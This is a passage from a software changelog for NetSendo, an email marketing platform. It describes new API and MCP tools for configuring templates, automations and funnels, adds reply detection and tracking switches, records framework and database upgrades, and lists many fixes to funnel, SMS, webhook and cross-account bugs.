- **Click and open tracking can be switched off per mailbox and per message:** NetSendo always rewrote links to `/t/click` and added the open pixel. New columns `mailboxes.tracking_enabled` (default on; Settings → Mailboxes → *Track clicks and opens*) and `messages.tracking_enabled` (`null` = as the mailbox; editor → *Click and open tracking*; API `tracking_enabled` on messages, `email/send` and `email/batch`). Off: links stay as written, no pixel, and the provider is told not to track — SendGrid gets `tracking_settings` with click (HTML and text) and open tracking disabled for that message, SendGrid's SMTP relay (`*.sendgrid.net`) an `X-SMTPAPI` header with the same filters; system emails from such a mailbox switch SendGrid tracking off too. Clicks and opens of such mail are not counted, and automations and funnel conditions on opens or clicks do not see them. Per-link switches in *Tracked links* still apply when tracking is on. Covered by `tests/Feature/TrackingSwitchTest.php`.
  - Migration `2026_10_07_120000_add_plain_text_and_tracking_to_messages_and_mailboxes.php` adds the three columns.

- **AI agents can configure NetSendo over the API and MCP, not only in the browser:** the API and the MCP client covered subscribers, lists, campaigns, A/B tests and funnels, but templates, system emails and pages, automation rules, subscription forms, list sending schedules, tags, custom fields and webhooks could only be managed in the panel. Every new endpoint is scoped to the API key's account (another account's record answers 404) and reuses existing permissions, so current MCP keys work without being re-issued: `lists:*` (system emails/pages, list settings, forms, tags and custom fields — writes), `messages:*` (templates, campaign actions), `funnels:*` (automation rules), `webhooks:*`. Destructive calls on records with data attached answer 409 until `confirm=true`. The MCP client registers 140 tools (was 77); the generic `NetSendoApiClient.request()` backs the new ones. The MCP page in *Marketplace* and the suggested agent prompt list them. Covered by the new `tests/Feature/Api/{SystemContent,Template,Automation,TagAndCustomField,Webhook,ListSettingsAndForms,MessageApiExtras}ApiTest.php` files.
  - **System emails and pages** — `GET /api/v1/system-emails`, `GET|PUT /api/v1/system-emails/{slug}`, `PUT /api/v1/system-emails/{slug}/active`, `DELETE /api/v1/system-emails/{slug}?list_id=` and the same for `/api/v1/system-pages` (title, content, access, renaming a list override). Rows are addressed by slug and an optional `list_id`, with the panel's copy-on-write overrides: editing for a list creates its override, `DELETE` returns the list to the global default. The global defaults are instance-wide, so only the account owner (not a team member) may edit them over the API. The single response lists the placeholders the slug needs (e.g. `[[activation-link]]`). MCP: `list_system_emails`, `get_system_email`, `update_system_email`, `set_system_email_active`, `reset_system_email`, `list_system_pages`, `get_system_page`, `update_system_page`, `reset_system_page`. (What the panel once called *system messages* are the system pages; `SystemMessage` has had no table since `2025_12_21_210000`.)
  - **Email templates** — `GET|POST /api/v1/templates`, `GET|PUT|PATCH|DELETE /api/v1/templates/{id}`, `POST /api/v1/templates/{id}/duplicate`, `POST /api/v1/templates/{id}/preview` (placeholders filled for a subscriber or sample data, unknown placeholders reported), `GET /api/v1/template-categories`, `GET /api/v1/template-blocks/types` and saved builder blocks under `/api/v1/template-blocks`. A template is HTML (`content`) or builder blocks (`json_structure`, from which MJML is generated as on save in the builder). System starter templates are readable and can be duplicated, never changed. MCP: `list_templates`, `get_template`, `create_template`, `update_template`, `delete_template`, `duplicate_template`, `preview_template`, `list_template_categories`, `list_template_block_types`, `list_template_blocks`, `create_template_block`, `update_template_block`, `delete_template_block`.
  - **Automation rules** — `GET /api/v1/automations/options` (every trigger event with its filters, condition type and action type with its config fields, types, examples and the kind of id each takes), `GET|POST /api/v1/automations`, `GET|PUT|PATCH|DELETE /api/v1/automations/{id}`, `POST /api/v1/automations/{id}/toggle`, `POST /api/v1/automations/{id}/duplicate` and `GET /api/v1/automations/{id}/logs`. Rules are validated with the builder's rules (moved to `AutomationRule::validationRules()`, the panel uses the same) and against what the engine understands: triggers nothing emits, filters a trigger ignores, missing action settings and ids from another account are rejected. Rules kept in sync with an autoresponder trigger are returned `read_only` and cannot be changed over the API. MCP: `get_automation_options`, `list_automations`, `get_automation`, `create_automation`, `update_automation`, `set_automation_active`, `duplicate_automation`, `delete_automation`, `get_automation_logs`.
  - **Campaigns and autoresponders** — create/update accept `trigger_type` + `trigger_config` (synced to an automation rule exactly like the editor; the editor's logic moved to `App\Services\Messages\MessageEditorService`, used by both), `send_in_subscriber_timezone`, `tag_ids`, `translations`, `tracked_links`, `crm_contact_ids` / `excluded_crm_contact_ids` and `ab_test_config`; update also takes the lists and exclusions. `GET /api/v1/messages/{id}` returns everything the editor edits. New `POST /messages/{id}/test`, `GET|POST /messages/{id}/preview`, `POST /messages/{id}/duplicate`, `POST /messages/{id}/toggle-active`, `GET /messages/{id}/recipients-count`, `POST /messages/{id}/resend-failed` and `POST /messages/{id}/send-to-missed` (the last two need `confirm=true`), also under `/campaigns`. MCP: `send_campaign_test`, `preview_campaign`, `duplicate_campaign`, `set_campaign_active`, `get_campaign_recipient_count`, `resend_campaign_failed`, `send_campaign_to_missed`; `create_campaign` / `update_campaign` expose the new fields and `template_id`.
  - **Lists, sending schedule and forms** — list create/update accept every setting of the list editor (tags, co-registration and sync options, required fields, resubscription reset, the validated `settings` document, deep-merged); `GET /api/v1/lists/{id}` returns the whole configuration. `GET|PUT /api/v1/lists/{list}/cron-settings` (a list's sending windows and per-minute limit), `GET|PUT /api/v1/settings/list-defaults` (account defaults for lists; the instance-wide CRON settings only for the account owner). Subscription forms: `GET|POST /api/v1/forms`, `GET|PUT|PATCH|DELETE /api/v1/forms/{id}`, `POST /api/v1/forms/{id}/duplicate`, with the hosted URL and HTML / JavaScript / iframe embed codes. MCP: `get_list_cron_settings`, `update_list_cron_settings`, `get_list_defaults`, `update_list_defaults`, `list_forms`, `get_form`, `create_form`, `update_form`, `delete_form`, `duplicate_form`.
  - **Tags, custom fields and webhooks** — `POST /api/v1/tags`, `PUT|PATCH|DELETE /api/v1/tags/{id}`, `POST /api/v1/custom-fields`, `PUT|PATCH|DELETE /api/v1/custom-fields/{id}` (the panel's name, type, options and scope rules; `lists:write`). The webhook API already existed; the MCP client now has `list_webhook_events`, `list_webhooks`, `get_webhook`, `create_webhook`, `update_webhook`, `delete_webhook`, `test_webhook` and `regenerate_webhook_secret`, plus `create_tag`, `update_tag`, `delete_tag`, `get_custom_field`, `create_custom_field`, `update_custom_field`, `delete_custom_field`.
- **Funnels can be built, changed and started over the API:** `POST /api/v1/funnels/{id}/steps` accepted only a few settings, so most of a step could not be configured without the builder. It now takes every setting of the step types the engine runs — SMS text, delays in weeks, *wait until* (date, weekday, time, time zone), a condition's *wait for condition* and reminders, action settings, goals — and adds `wait_until` and `goal` steps as well. New `PUT /api/v1/funnels/{id}/steps/{stepId}` changes a step's settings and connections (`next_step_id`, and `next_step_yes_id`/`next_step_no_id` for a condition; only to steps of the same funnel, `null` disconnects). New `DELETE /api/v1/funnels/{id}/steps/{stepId}` deletes a step: steps that led to it lead to its next step, and enrollments on it continue there; the start step cannot be deleted. New `POST /api/v1/funnels/{id}/subscribers` enrolls a subscriber of the account (`subscriber_id` or `email`) in an active funnel and runs it up to the first wait — until now nothing could start a funnel with the *manual* trigger. All require `funnels:write`. Covered by `tests/Feature/Api/FunnelApiTest.php`.
- **MCP client 1.5.0 builds whole funnels:** `add_funnel_step` sent only a step's type, name, email, delay and condition type, so an assistant could not set a condition's details, an action, an SMS, a *wait until* or reminders, and had no way to fix a step once added. It now passes every step setting the API accepts (including the path after a condition, `branch`), and new tools cover the rest: `update_funnel` (name and trigger), `update_funnel_step` (settings and connections), `delete_funnel_step` and `enroll_subscriber_in_funnel`. `get_funnel` lists each step with the settings of its type and its connections. The MCP page in *Marketplace* and the suggested agent prompt name the new tools. Published to npm as `@netsendo/mcp-client@1.5.0`; Docker installs get it when the `mcp` service is rebuilt.
- **Reply detection — a subscriber's reply reaches the CRM, automations and lead scoring:** `App\Events\CrmContactReplied` had listeners (a CRM history entry, the `crm_contact_replied` trigger in `TriggerAutomationsListener`, the *Email Replied* scoring rule every account gets by default, +25 points), but nothing dispatched it, because nothing read replies: the bounce IMAP scanner reads only the Return-Path mailbox and keeps only delivery reports. The listeners were broken as well. `CrmEventListener` wrote a CRM activity of type `email_reply`, which the `crm_activities.type` enum does not allow (a `QueryException` in MySQL strict mode and on SQLite, thrown to the dispatcher). No rule could use `crm_contact_replied`, which was missing from `AutomationRule::TRIGGER_EVENTS` and from the MySQL `automation_rules.trigger_event` enum.
  - **Settings → Mailboxes → edit → *Reply detection*** takes the IMAP login of the inbox that receives replies (the sender or Reply-To address), with a connection test. `replies:process-mailboxes` scans it every five minutes. The inbox is the user's own, so the folder is opened read-only (`EXAMINE`) and messages are fetched with `BODY.PEEK`: nothing is marked as read, moved or deleted. The highest IMAP UID read is stored with the folder's UIDVALIDITY, so a scan reads only messages that arrived since the previous one. The first scan, and the first after the server, folder or login changes, looks back one day. Headers are downloaded first, and a full message only when it is a reply from a subscriber.
  - **What counts as a reply:** a message from the address of one of the mailbox owner's subscribers with `In-Reply-To` or `References`, or a subject starting with `Re:`, `Odp:`, `AW:`, `SV:` or a similar prefix. A new conversation does not count. Automatic messages are skipped: `Auto-Submitted` other than `no`, `X-Autoreply` / `X-Autorespond`, `Precedence: bulk|junk|list|auto_reply`, `List-Id` / `List-Unsubscribe`, an empty `Return-Path`, `multipart/report`, and out-of-office subjects (*Automatic reply*, *Odpowiedź automatyczna*, *Out of Office* and others). So are messages from the mailbox's own addresses.
  - **A recorded reply** adds *Email Reply* to the contact's history with the subject and the first ~300 characters of the reply, without the quoted conversation. It runs rules on the new *💼 CRM: Kontakt odpowiedział* trigger and applies the *Email Replied* scoring rules. A subscriber not yet in the CRM is added as a lead with source `email_reply`; a contact deleted from the CRM is not brought back. The reply's Message-ID is stored with the activity, so a reply read twice (a recreated folder, two mailboxes on one inbox) is recorded once. No notification is sent; an automation with *Notify administrator* can send one.
  - **Migrations** add the reply inbox columns to `mailboxes` and, for MySQL, `email_reply` to the `crm_activities.type` enum and `crm_contact_replied` to the `automation_rules.trigger_event` enum. The rules run once per reply, from `TriggerAutomationsListener`. Notes in a CRM contact's history now keep their line breaks. Covered by `tests/Feature/CrmContactReplyDetectionTest.php`.

### Changed

- **Inactive subscribers are no longer recipients at all — neither planned nor counted:** since 2.1.3 the CRON send gate skips a subscriber marked *Inactive* (`is_active_global = false`). The recipient sync still planned them for every broadcast of their lists, though, so every audience figure counted them: a message's planned recipients, the editor's *Estimated recipients*, the autoresponder schedule and *Send to missed*, and the A/B test split. The 2.1.3 note "Contacts are still planned as recipients, so audience counts do not change" no longer holds.
  - **One audience definition.** `SubscriberFieldFilterService::audienceQuery()` now requires the flag. `Message::getUniqueRecipients()` and `Message::getQueueScheduleStats()` had repeated the list query by hand; both now build on it, so the queue sync, the schedule and the estimate cannot drift apart. Individually picked CRM contacts are filtered the same way. A broadcast therefore plans no queue entry for an inactive member: they appear in its report neither as skipped nor as sent, and `planned_recipients_count` leaves them out. A `POST /api/v1/email/batch` sent to a list left them out when it was accepted, and the first sync no longer adds them back (in 2.1.3 it planned them, and the gate then skipped them).
  - **Entries planned before a deactivation are left to the send gate.** The sync drops the pending entries of subscribers who left the audience, marking them skipped with *Subscriber removed from list or unsubscribed*. A subscriber who is only marked inactive is exempt: their entry stays planned, and the CRON gate skips it once it is due with *Subscriber is marked inactive*, exactly as in 2.1.3. An autoresponder step still ahead therefore still waits for the contact to be reactivated. Brain's `PerformanceTracker`, which counts skipped entries whose reason mentions unsubscribing, does not count a deactivation as an unsubscribe. The autoresponder schedule does not count such a waiting entry as *pending*. A contact who is inactive and has also left the list keeps that entry until it is due and is then skipped as inactive; reactivated before then, the next sync drops the entry as before.
  - **Reactivating** a contact (*Active* in the interface or the API, a double opt-in confirmation, the resubscribe link) makes them a recipient again. The next sync plans them for broadcasts that have not started sending, and an autoresponder step still ahead goes out — through the waiting entry, or one the sync backfills as for any other member. Delivery is otherwise unchanged from 2.1.3: `POST /api/v1/email/send` to an inactive contact is still skipped by CRON. List member counts still include inactive members, who remain on the list. Covered by `tests/Feature/InactiveSubscriberAudienceTest.php` and `tests/Feature/InactiveSubscriberDeliveryTest.php`.
- **MySQL 8.4 LTS instead of 8.0 in `docker-compose.yml` and `docker-compose.dev.yml`:** MySQL 8.0 reached end of life in April 2026 and gets no more security fixes. 8.4 is the current long-term release.
  - **The server flags changed with it.** 8.4 no longer knows `--default-authentication-plugin`: started with the old `command:` it exits at once (`unknown variable 'default-authentication-plugin=mysql_native_password'`). It also switches `mysql_native_password` off, so the database user an 8.0 install created could no longer log in. The `db` service now runs with `--mysql-native-password=ON --authentication-policy=mysql_native_password,,`: existing users keep logging in, and a fresh install creates its user with the same plugin as before, which the MariaDB `mysqldump` in the app image (used by backups) can authenticate with over the internal network.
  - **Upgrading an existing install** takes a new `docker-compose.yml` (`db` image and `command:` together) and `docker compose up -d`. MySQL upgrades the data directory on first start, which takes a moment. The upgrade cannot be reversed (8.4 data does not start on 8.0), so take a database backup first. Tested on a copy: all migrations on 8.0, the same volume started on 8.4 (the app logs in, every migration reported as run, `mysqldump` with the app's options works), and all migrations on a fresh 8.4. An install that keeps its old `docker-compose.yml` stays on 8.0 and keeps working with the new app image.
- **The SMTP relay image (`docker/haraka`) and the MCP client image (`mcp/Dockerfile`) run on Node.js 24 LTS** instead of Node 20 (end of life since April 2026) and Node 22. Haraka 3.0.3 starts and answers SMTP on it unchanged.
- **MCP client: `zod` 4 instead of 3** (zod 3 can exhaust memory on oversized collections, GHSA-mrhx-c7xc-m3w5) and `@modelcontextprotocol/sdk` 1.32. All 140 tools register as before. Their input schemas differ only in form: `$ref`s are inlined, integers carry their safe bounds, emails a pattern, and nested objects no longer reject extra keys. `npm audit` of the client reports no vulnerabilities, development tooling (vitest 5) included. Published as `@netsendo/mcp-client@1.6.0`, which also carries the 140 tools for configuring NetSendo listed under *Added*.
- **Dependency updates and audits are automated:** Dependabot (`.github/dependabot.yml`) opens weekly pull requests for Composer and npm (`src/`, `mcp/`), the Dockerfiles and GitHub Actions, with minor and patch updates grouped. The new *Dependency Audit* workflow runs `composer audit` and `npm audit` (`src/`, `mcp/`) on every lock file change and every Monday, so an advisory published after a release shows up as a failed check.
- **Laravel 13 instead of 12:** Laravel 12 gets security fixes only until February 2027. Upgraded to `laravel/framework` 13.40 (earlier 13.x releases are blocked by advisories that 13.40 fixes), together with `laravel/tinker` 3, `pragmarx/google2fa-laravel` 3 (Laravel 13 support; the two-factor setup and code check use the same `Google2FA` calls) and `spatie/laravel-backup` 10 with `spatie/db-dumper` 4 (Laravel 13 support).
  - **CSRF:** the middleware is now `PreventRequestForgery` (`$middleware->preventRequestForgery(except: …)` in `bootstrap/app.php`, same excluded paths). It additionally accepts a request whose `Sec-Fetch-Site` header is `same-origin` and otherwise checks the token as before, so nothing that passed before is rejected.
  - **Unchanged on purpose:** sessions stay PHP-serialized (switching to JSON would sign everyone out), the cache keeps unserializing objects as before, and the cache, Redis and session cookie names already used the Laravel 13 form, so nobody is signed out and no cache is lost by the upgrade.
  - **Backups** were run end to end on the new versions: `backup:run --only-db` from the app image against MySQL 8.4 (MariaDB `mysqldump` with the configured `--ssl=0`) and against SQLite. `config/backup.php` works as it is; the package's new keys (`verify_backup`, `continue_on_failure`, webhook notifications, `log_channel`) keep their defaults.
- **Inertia 3 instead of 2** (`inertiajs/inertia-laravel` 3.7, `@inertiajs/vue3` 3.11). Page visits and form submissions no longer go through Axios but through Inertia's own client; the app's direct `axios` calls (webinar chat, editors, API calls) are unchanged and keep the Echo socket header. The root template's `<title inertia>` is now `<title data-inertia>`. Checked in a browser: navigation between pages, page titles, a profile save reaching the database, validation errors on a wrong password, and font sizes in the message editor. The full test suite has the same results as on Laravel 12 with Inertia 2.
- **The app image installs Node.js 24 LTS** for its frontend build instead of Node 25, which reached end of life in June 2026.
- **Not upgraded yet:** `stripe/stripe-php` stays on 19.x (22.x moves to a newer Stripe API version and needs a test of real payments and webhooks), `mjml-browser` on 4.x (5.x makes compiling asynchronous and changes the generated email HTML, so builder templates need a visual check), `marked` on 17.x (18.x renders some malformed Markdown differently) and PHPUnit on 11.x. None of them has a known vulnerability.

### Fixed

- **Container start no longer reports "❌ WARNING: 0 migration(s) still pending":** the check after migrating appended a second `0` to `grep -c`'s own `0` (`grep -c … || echo "0"`), so the count never equalled `0` and every start of the `app` container logged the warning although nothing was pending (`docker/php/docker-entrypoint.sh`). The check before migrating is left as it is: there the same quirk makes a fresh database, whose `migrate:status` fails, still run its migrations.
- **CRON sends ignored the list's sending headers and the sending mailbox's headers and bounce Return-Path — behaviour change for existing installs:** `SendEmailJob::resolveHeaders()` read the list headers from `$subscriber->contactList`, a relation removed long ago, so *List → Sending → headers* never applied. The mailbox headers and the Return-Path came from the job's explicit mailbox or the message's, not from the mailbox that actually sends: mail sent through a list's default mailbox, the account default, or a fallback mailbox allowed to send the type went without that mailbox's custom headers, and only automation sends had a Return-Path. Headers are now resolved for the mailbox `handle()` resolved, and the list headers are those of the list the subscriber gets the message from (else the message's first list). Names are matched case-insensitively and `list_unsubscribe` is `List-Unsubscribe`, so two sources no longer send the header twice; `Return-Path` stays system-only. **After the update, list header settings and the bounce Return-Path of the sending mailbox apply to every send.** Covered by `tests/Feature/SendEmailJobHeadersTest.php`.
- **SMTP and Gmail sends with a bounce mailbox failed:** both added `Return-Path` as a text header, which Symfony Mailer rejects (`The "Return-Path" header must be an instance of PathHeader`), so the send threw before reaching the server — until now only for automation sends, which were the only ones with a Return-Path (see above). It is set as the envelope sender now. SendGrid's API drops it: SendGrid sets its own envelope sender and processes the bounces.
- **The *unsubscribed confirmation* email and the new-subscriber notification were never sent:** both listeners (`SendUnsubscribeConfirmation`, `SendNewSubscriberNotification`) queue on `notifications`, and the `queue` service of `docker-compose.yml` ran `php artisan queue:work` without `--queue`, which reads `default` only. Both were also pinned to the `database` connection, so with `QUEUE_CONNECTION=redis` (as the README suggests) the jobs went to the `jobs` table, which no worker read and the entrypoint empties at every start. The listeners now use the default connection, and the worker in `docker-compose.yml` and `docker-compose.dev.yml` runs `queue:work --queue=default,notifications`. **An existing `docker-compose.yml` is not changed by `docker compose pull`: edit the `queue` command** (or the `--queue` of a supervisor/systemd worker). With `QUEUE_CONNECTION=database` the jobs queued so far go out once a worker reads `notifications` — check and clear the backlog first, see *DOCKER_INSTALL.md → Unsubscribe Confirmations or New-Subscriber Notifications Not Sent*. Covered by `tests/Feature/NotificationsQueueTest.php`.

- **Switching a system email off for a list did nothing:** the inactive list override fell back to the active global default, so the email still went out with the global text. `SystemEmail::getBySlug()` now honours the list's switch. **Lists switched off in the panel stop sending those emails after the update.** `preference_confirm` and `unsubscribe_request` keep their built-in fallback text.
- **Accounts could change each other's settings in the panel:** resetting or editing a system email/page override, and toggling a system email, did not check that the override's list belongs to the user; a custom field and a subscription form (on update) could be attached to another account's list; the automation builder offered every account's tags and every user of the instance as a CRM assignee. All are limited to the user's own account now.
- **Automations ran for other accounts' events:** a rule without trigger filters ran for every account's events, including their subscribers. A rule now runs only for events of its own account.
- **Automation actions and filters that never worked:** *Update field* looked custom fields up by a column that does not exist and never wrote them; *CRM: create deal* failed without expected close days; duplicating a default or a message-synced rule failed or produced a copy the message would overwrite; the *Specific link clicked* filter compared against a key the click event never sends.
- **The per-list sending schedule (list editor → CRON tab, email and SMS lists) never took effect:** the tab was saved into the list's settings JSON (for email lists it was dropped altogether), while the dispatcher reads the per-list schedule table, and the editor read fields that do not exist, so it always showed the global schedule. The tab now saves to and shows the real per-list schedule and limit, rejects a window that ends before it starts, and copying a list copies its schedule (it wrote nonexistent columns). **A list saved with custom CRON settings gets them enforced after the update.** Old values left in the settings JSON are not migrated. Covered by `tests/Feature/ListCronSettingsWebTest.php`.
- **Saving Settings → Defaults wiped other account settings** (CRM, campaign advisor, currency, form defaults); it now merges into them.
- **API:** partial list `settings` updates replaced arrays such as `queue_days` index by index, leaving stale days; activating a draft autoresponder with `PUT /messages/{id}` left it unsent; `template_id` rejected public system templates; `PUT /webhooks/{id}` with `"is_active": null` returned a 500; `sort_by` on tags and custom fields went unchecked into the query.
- **MCP:** `get_account_info` returned an empty name, email and version and `test_connection` reported "NetSendo undefined" (`GET /api/v1/account` wraps the account in `data` and had no version — it now returns `version`); `create_campaign` with `scheduled_at` left a draft; `list_custom_fields` and `list_tags` reported fields the API does not return and omitted the real ones.
- **Message preview** filled the preheader with data of another account's subscriber when given their id.
- **No SMS was ever sent — behaviour change for existing installs:** `SendSmsJob` filled in placeholders through `PlaceholderService::process()`, a method that has never existed, so since SMS sending was added (December 2025) every SMS job — broadcasts, autoresponders, `POST /api/v1/sms/send` and the batch endpoint — ended in `Call to undefined method` before reaching the provider, was retried three times and failed. It now uses `replacePlaceholders()`, as emails do. SMS already marked failed are not re-sent; everything queued from the update on goes out through the account's SMS provider. Covered by `tests/Feature/FunnelStepExecutionTest.php`.
- **Webhooks and n8n workflows on `sms.sent` and `sms.failed` never fired:** both events are in the webhook catalogue (`Webhook::EVENTS`) and offered by the n8n trigger, but nothing dispatched them — only `sms.queued`, from the SMS API. `SendSmsJob` (broadcasts, autoresponders, `POST /api/v1/sms/send` and `/sms/batch`) and `SendFunnelSmsJob` (funnel SMS steps) now dispatch `sms.sent` once the provider has accepted an SMS and `sms.failed` once it will not go out. A rejection by the provider, a subscriber without a phone number, no active provider or a reached daily limit report `sms.failed` at once; an exception (a gateway timeout, say) is retried, and `sms.failed` goes out once, from the job's `failed()`, after the third attempt has failed too — a retry that goes through reports only `sms.sent`. Both jobs send the same fields: `message_id` (campaign or API SMS) or `funnel_step_id` (funnel SMS), the other one `null`; `subscriber_id`, `phone` and `provider` (the provider's name, `null` when none was found). `sms.sent` adds `content` with placeholders filled in, `provider_message_id`, `credits` and `parts`; `sms.failed` adds `error` and `error_code` — the provider's code, or `NO_PHONE`, `NO_PROVIDER`, `DAILY_LIMIT` or `EXCEPTION`. A webhook that cannot be dispatched is logged and does not fail the job, so it cannot get the SMS sent again. SMS sent or failed before the update are not reported. The sample payloads in `docs/N8N_SMS_IMPLEMENTATION.md`, which described fields nothing sent, now match. Covered by `tests/Feature/SmsWebhookEventsTest.php`.
- **Funnels did little beyond their first email — behaviour change for existing installs:** the funnel engine and builder offered triggers, step types, conditions and actions that did nothing, or failed.
  - **Triggers start funnels.** Nothing read a funnel's trigger: a funnel set to start on a list signup, a form or a tag never enrolled anyone, and only an automation's *Start funnel* action put subscribers into a funnel. The queued `EnrollInTriggeredFunnels` listener now enrolls on `SubscriberSignedUp` (list signup, while the membership is still active; form — its own signup event, or the confirmation of a double opt-in signup made through that form) and on `TagAdded` (the trigger tag's name, case-insensitive), in active funnels of the same account, once per subscriber. **After the update every active funnel with such a trigger starts enrolling new signups and taggings**; subscribers who signed up or were tagged before are not enrolled retroactively. Review active funnels before deploying.
  - **Conditions.** *Email opened* and *Email clicked* called `Subscriber::trackingEvents()` and *Subscriber has tag* `Subscriber::hasTag()`, neither of which exists, and *Specific link clicked* was not evaluated at all. They now read `email_opens`/`email_clicks` (without a chosen email: the last one the funnel queued for the subscriber; a link by its URL) and the account's tag by name. `FunnelRetryService` re-checked waiting conditions with its own copy that knew fewer types, so a waiting *Field has value* was never met; it now uses the same evaluation.
  - **Actions.** *Add tag* and *Remove tag* passed the tag's name where `Subscriber::addTag()` needs a tag, *Unsubscribe from list* (and the *Unsubscribe* action after reminders run out) called `Subscriber::unsubscribeFromList()`, which did not exist, and *Send notification* only wrote a log line. Tags are now found by name (*Add tag* creates a missing one, as the automation action does); the new `unsubscribeFromList()` changes only an active membership, drops what is still planned for the list and fires `SubscriberUnsubscribed`, from the chosen list or else the trigger list of a list signup funnel; the notification is emailed to the chosen address or else the funnel owner, with `{{subscriber_email}}`, `{{subscriber_name}}` and `{{funnel_name}}`.
  - **SMS and "wait until" steps run.** Both were skipped. An SMS step queues its text through the new `SendFunnelSmsJob` (no message record, so nothing appears among SMS campaigns) and is skipped, like an email step, for a subscriber who is not deliverable or has no phone number. A *Wait until* step holds the enrollment until a date and time, the next chosen weekday at a time (new column `funnel_steps.wait_until_day`, migration `2026_09_14_160000_add_wait_until_day_to_funnel_steps_table.php`) or business hours (Monday to Friday, 9:00–17:00), in the step's time zone, else the owner's.
  - **Reminders.** A reminder without an email of its own looked for the condition step's email, which it never has: nothing was sent or counted, the warning was logged every minute and the *after exhausting attempts* action never applied. It now resends the email the condition is about, and when there is none it counts the attempt as skipped.
  - **Builder.** The email list offered only messages with status `ready`, which only Brain creates, so an email written in the editor could not be chosen; it now lists the account's emails. The ✓/✗ handles of a condition opened nothing, so its branches could not be connected; they do now, and a new connection replaces the old one on the same handle. A connection removed in the builder was kept on save. Conditions gained their settings (email, link, tag, field/operator/value, task ID) and *Wait for condition* with reminders — the engine supported them, but nothing could set or save them; *Unsubscribe* gained its list, *Send notification* its recipient, subject and message, *Wait until* its weekday. About twenty labels of the builder that were missing in every language (SMS, wait until, goal, A/B test, zoom, undo) were added in all four.
  - **Pausing and resuming.** Resuming set every paused enrollment to `active`, which nothing picks up: one paused during a delay or while waiting for its condition stayed there for good. It now returns to waiting (a delay already due resumes on the next run), and one paused before its step ran runs it. Enrollments waiting for a condition can be paused and are labelled in the funnel statistics.
  - **API.** `POST /api/v1/funnels/{id}/steps` created steps without connecting them, and the engine follows connections, not the order: a funnel built over the API completed right after its start step. A step is now connected after the previous one — `after_step_id`, else the last step — and inserted into the chain; after a condition it goes on the `yes` path unless `branch: "no"` is given. The endpoint also accepts `action_type`, `action_config` and `sms_content`, and rejects an unknown `condition_type` instead of storing it.
  - Covered by `tests/Feature/FunnelTriggerEnrollmentTest.php`, `tests/Feature/FunnelStepExecutionTest.php` and `tests/Feature/FunnelBuilderAndManagementTest.php`.
- **The funnel condition *Field has value* could not test standard fields, read other accounts' field defaults and compared loosely — behaviour change for existing funnels:** the condition read custom fields only, so a field typed as `first_name`, `email` or `language` never had a value; a subscriber with no value got the default of the first custom field of that name in the whole installation, whichever account it belonged to; and it compared with PHP's loose `==`, case-sensitively.
  - **Standard fields count.** The condition now reads, by name, a custom field of the subscriber's account, or else one of the subscriber's standard fields: email, first name, last name, phone, gender (`male`/`female`/`other`), language, source, device, IP address, signup date and confirmation date (`YYYY-MM-DD HH:MM:SS`); `fname` and `lname` stand for first and last name, as in placeholders. An account's own custom field of the same name (`gender` and `language` are not reserved names) keeps precedence, so conditions that already read it are unchanged.
  - **Custom fields are scoped to the account.** `Subscriber::getCustomFieldValue()` considers only the account's fields that apply to the subscriber: global ones, those of a list the subscriber is on and any the subscriber holds a value for (the global one first when a name is defined for both). The subscriber's own value wins; otherwise that field's default. `Subscriber::setCustomFieldValue()`, used by the subscriber API (`custom_fields`) and the Calendly integration, had the same unscoped lookup and could store a value on another account's field of the same name; it now writes to the account's field.
  - **Operators compare trimmed text, ignoring case**, as a message's field filters do on MySQL: *equals* and *does not equal* compare the whole text (a field without a value "does not equal" any text), *contains* is never met while its value is empty (it used to be met by everyone), and *is filled in* / *is empty* ignore surrounding whitespace — `0` now counts as filled in, where it used to be empty. Numbers are compared as text: `10.0` no longer equals `10`.
  - **Builder.** The free-text field name became a list of the standard fields and the account's custom fields (`conditionFields`, passed by `FunnelController::create()`/`edit()`), with hints for the values of gender, language and dates. A field saved earlier that is not on the list stays selected and is marked as such. Waiting conditions (`FunnelRetryService`) use the same evaluation. Covered by `tests/Feature/FunnelFieldValueConditionTest.php`.
- **The funnel A/B test (split) step did not branch:** the step drew each subscriber into a variant by weight and counted the enrollment, but every variant then continued on the step's single next step — nothing could give a variant a path of its own. The builder had one connection handle for the step, the builder save and `prepareForBuilder()` knew only `next_step_id` and the yes/no paths of a condition, and the API refused `split` steps.
  - **Each variant leads down its own path.** A variant's path is stored with it in `funnel_steps.split_variants` (`[{key, name, weight, next_step_id}]`, no migration); `key` identifies the variant, so renaming, reweighting or removing another variant keeps its path and its results. Variants saved earlier get `v1`, `v2`… by position, the order their test variants were created in. The engine continues on the drawn variant's path; a variant without one — every variant of an existing split step until it is connected — continues on the step's own next step, as before. A path to a step outside the funnel is ignored.
  - **The test follows the step.** The step's A/B test (`funnel_ab_variants`, matched by key) takes renamed, reweighted, added and removed variants when the funnel is saved or the step is reached, so weights changed after the test started are honoured. Removing a variant deletes its test variant and results.
  - **A declared winner takes the traffic.** Once conversions on goal steps declare a winner (`ABTestService::checkForWinner()`), every new subscriber takes the winner's path without being counted in the finished test (history `ab_test_winner_followed`); until now they all fell back to the default path. Removing the winning variant reopens the test for the variants left. `ProcessAbTestsJob` evaluates email A/B tests only and is unaffected.
  - **Builder.** A split step has a handle per variant (A, B, C…, like a condition's ✓/✗) and the `+` handle for the default path; a new connection replaces the one on the same handle. The variant list shows each variant's letter and where its subscribers go, removing a variant removes its path, and the block shows the variants' weights. Duplicating a funnel and funnel templates keep the variant paths. New labels in pl/en/de/es.
  - **API and MCP.** `POST /api/v1/funnels/{id}/steps` accepts `type: "split"` with `split_variants` (2–5 variants, `key`, `name`, `weight`; A and B, 50/50, by default) and `variant` (key or name) to add a step on that variant's path. `PUT /api/v1/funnels/{id}/steps/{stepId}` sets a variant's path with `split_variants[].next_step_id` (a variant naming none keeps its path) and `DELETE` reconnects variant paths that led to the deleted step. The MCP client (1.5.1) passes `split`, `split_variants` and `variant`, and `get_funnel` shows each split step's variants.
  - **Funnel statistics page.** It failed on every funnel — `FunnelService::calculateTimeMetrics()` used an unimported `FunnelSubscriber` and a nonexistent `enrolled_at` column — so the A/B test results could not be seen; completion times now use `entered_at`.
  - Covered by `tests/Feature/FunnelSplitStepTest.php`.
- **Automation rule conditions on a field failed and stopped every rule for their event — behaviour change for existing rules:** *Field equals*, *Field not equals*, *Field contains*, *Field is empty* and *Field is not empty* looked a custom field up by a `slug` column that `custom_fields` does not have. On MySQL the query failed (`Unknown column 'slug'`), and since conditions are checked before any rule runs, the error ended the whole event: no automation rule for it ran — neither the account's other rules nor, when the failing rule had no trigger settings, other accounts' rules (on SQLite the condition was quietly never met). The builder also had no way to choose the field, so a field condition saved there had none.
